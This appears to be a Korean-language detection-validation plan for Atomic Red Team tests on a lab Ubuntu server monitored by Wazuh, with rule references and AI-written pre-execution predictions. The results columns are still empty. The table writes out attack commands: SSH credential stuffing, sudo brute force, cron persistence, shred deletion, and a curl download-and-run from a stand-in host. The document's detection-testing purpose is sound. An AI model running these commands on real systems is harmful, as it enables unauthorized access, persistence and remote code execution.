# Atomic Red Team Linux 재검증 (2026-12)

- 설계: `../docs/superpowers/specs/2026-12-13-atomic-revalidation-design.md` · 실행 계획: `../docs/superpowers/plans/2026-12-13-atomic-revalidation.md`
- 대상: 업무망 웹 서버 `target-web` (10.10.10.20, Ubuntu 22.04.5, Wazuh 에이전트 4.14.11, 그룹 `web-servers`)
- 원칙: **예측은 실행 전에 적고 고치지 않는다.** 미탐도 그대로 기록한다. 수집 설정·룰은 이번에 바꾸지 않는다.
- 시각은 모두 UTC.

## 1. 환경

| 항목 | 값 | 확인 |
|---|---|---|
| 스냅샷 | `before-atomic` (2026-12-13, **VM을 끈 상태**에서 생성). 처음 시도한 라이브 스냅샷은 90%에서 41분 멈춰(게스트 무응답) 강제 종료 후 다시 찍음 | `VBoxManage snapshot target-web list` |
| target-web sudo | 비밀번호 필요 → 시험 중에만 임시 NOPASSWD(`/etc/sudoers.d/99-atomic-temp`), 스냅샷 복원으로 제거 | `sudo -n true` |
| 에이전트 수집(auth.log·syslog) | 파일이 아니라 **journald**로 수집(`<location>journald</location>`) — sshd·sudo·cron 메시지가 여기로 들어옴. 그 밖에 nginx 로그·dpkg.log | `/var/ossec/etc/ossec.conf` localfile |
| 에이전트 FIM `/etc` 주기 | `/etc,/usr/bin,/usr/sbin`·`/bin,/sbin,/boot` 를 **43200초(12시간) 주기** 검사, `scan_on_start` yes(부팅 때 1회). 실시간 감시는 그룹 설정의 `/var/www/html`뿐 | 同 syscheck |
| 경보 조회 | Wazuh 서버 `/var/ossec/logs/alerts/alerts.json` (dongwoo를 `wazuh` 그룹에 임시 추가) | |
| 룰 100110(방화벽 차단 → Wazuh) 동작 | (Wazuh 서버 접속 후 확인) | |
| 시계 | target-web·노트북 오차 0초(05:07 UTC 측정). NTP는 미동기 — 방화벽이 UDP 123을 허용하지 않음(C5는 53·80·443만) | `date -u` 비교, `timedatectl` |
| PowerShell | **7.7.1** (deb 7.7.1-1) — Microsoft Learn "Install PowerShell on Ubuntu"(2026-09-09 갱신본)의 Microsoft 패키지 저장소 절차 | `pwsh --version` |
| Invoke-AtomicRedTeam | 모듈 **2.1.0**, `Install-AtomicRedTeam -getAtomics -InstallPath /opt/AtomicRedTeam` (root로 실행하므로 /opt) | `(Get-Module Invoke-AtomicRedTeam).Version` |
| atomics 버전 | `redcanaryco/atomic-red-team` master `a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6` (2026-11-06T23:36:18Z, 2026-12-13 조회). 설치된 atomics 파일 시각 2026-11-06 15:36:18(UTC−8 기준 압축 시각) = 같은 커밋 | GitHub API · `ls --full-time` |

## 2. 예측 근거로 쓴 Wazuh 기본 룰 (v4.14.1 룰셋 원문, 2026-12-13 확인)

| 룰 | 레벨 | 설명 | 조건 |
|---|:-:|---|---|
| 5710 | 5 | sshd: 존재하지 않는 사용자로 로그인 시도 | `invalid user` |
| 5712 | 10 | sshd: 무차별 대입(존재하지 않는 사용자) | 5710이 120초 안에 8번 |
| 5760 | 5 | sshd: 인증 실패 | `Failed password` 등 |
| 5763 | 10 | sshd: 무차별 대입(인증 실패) | 5760이 120초 안에 8번 |
| 5401 | 5 | sudo 실패 | `incorrect password attempt` |
| 5404 | 10 | sudo 3회 실패 | `3 incorrect password attempts` |
| 5402 | 3 | root로 sudo 성공 | `; USER=root ; COMMAND=` |
| 5403 | 4 | 처음 sudo를 쓴 사용자 | 최초 발생 |
| 2832 | 5 | crontab 변경 | crond/crontab 로그 `REPLACE` |
| 2833 | 8 | root crontab 변경 (T1053.003) | `REPLACE (root)` |
| 554 / 550 / 553 | 5 / 7 / 7 | FIM 파일 추가 / 변경 / 삭제 | syscheck |

출처: `wazuh/wazuh` 태그 v4.14.1 `ruleset/rules/` — 0095-sshd_rules.xml, 0020-syslog_rules.xml(sudo·cron), 0015-ossec_rules.xml. 에이전트·매니저는 4.14.11이라 룰셋이 조금 다를 수 있음(미검증).

## 3. 테스트와 결과

> "실행 명령"은 Atomic YAML 기준이고, 실행 직전 `-ShowDetails` 출력과 대조해 다르면 고친다.
> Claude 예측은 2026-12-13 실행 전에 작성. "복습 메모" 칸은 실행 후 공부하면서 채운다(어느 단계 — 흔적·수집·룰 — 에서 예측이 맞거나 틀렸는지).

| # | 기법 · 테스트 (GUID) | 변형 | 실행 명령 | Claude 예측 | 복습 메모 | 실행 시각 | 실제 경보 | 판정 | 미탐 원인 |
|:-:|---|---|---|---|---|---|---|---|---|
| 1 | T1110.004 SSH Credential Stuffing From Linux (4f08197a) | 기본(`localhost`) | `credstuffuserpass.txt`(기기 기본 계정 목록, 사용자명 약 200종)의 각 줄로 `sshpass … ssh` | 대부분 없는 사용자 → **5710 다수 + 5712**. `root` 줄은 5760, 8회 넘으면 5763. 단 auth.log를 수집하지 않으면 전부 미탐 | | | | | |
| 2 | T1110.001 SUDO Brute Force - Debian (ba1bf0b6) | 기본 | root로 `useradd -G sudo … art` → `art`로 `sudo_bruteforce.sh` 실행(비밀번호 5개를 `sudo -S`로 2초 간격 시도, 4번째 `password123`이 정답) | 실패 3회 → **5401 ×3**(호출마다 1회 실패라 5404는 안 날 것), 성공 → **5402 + 5403**. 사용자 추가 경보는 룰 미확인 | | | | | |
| 3① | T1070.004 Delete a single file (562d737f) | 기본(`/tmp/victim-files/`) | `rm -f /tmp/victim-files/T1070.004-test.txt` | **미탐**(`/tmp`는 FIM 감시 밖) | | | | | |
| 3② | 同 | `/var/www/html/atomic-t1070/` | 사전 조건으로 파일 생성 → `rm -f …` | 생성 **554**, 삭제 **553**(실시간 감시 경로) | | | | | |
| 4 | T1070.004 Overwrite and delete with shred (039b4b10) | `/var/www/html/atomic-shred.txt` | `shred -u /var/www/html/atomic-shred.txt` | 생성 554, 덮어쓰기 550(나올 수도, 삭제가 빨라 놓칠 수도), 삭제 **553** | | | | | |
| 5 | T1053.003 Add script to /etc/cron.d (078e69eb) | 기본 | `echo "…" > /etc/cron.d/persistevil` | 즉시 경보 **없음**(crontab 명령을 안 써 2832 안 남, `/etc`는 주기 검사). 즉시 검사 시 554 | | | | | |
| 6 | T1053.003 Replace crontab with referenced file (435057fb) | 기본 | `crontab -l > /tmp/notevil` → `echo "* * * * * /tmp/evil.sh" > /tmp/persistevil && crontab /tmp/persistevil` | root로 실행하면 **2832 + 2833**. syslog를 수집하지 않으면 미탐 | | | | | |
| 7① | T1105 Linux Download File and Run (bdc373c5) | 기본(GitHub raw, 443) | `curl -sO <atomic.sh URL>; chmod +x atomic.sh \| bash atomic.sh` — `atomic.sh`는 "Hello From Atomic Red Team" 출력만 함 | **미탐**(443 허용, 프로세스 감사(auditd) 없음) | | | | | |
| 7② | 同 | `http://example.com:8080/atomic.sh` | 같은 명령, URL만 변경 | 다운로드 실패, OPNsense 차단 로그 → **100110**(Task 1에서 동작 확인 시) | | | | | |

## 4. 요약

(실행 후 작성)

## 5. 배운 점

(실행 후 작성)
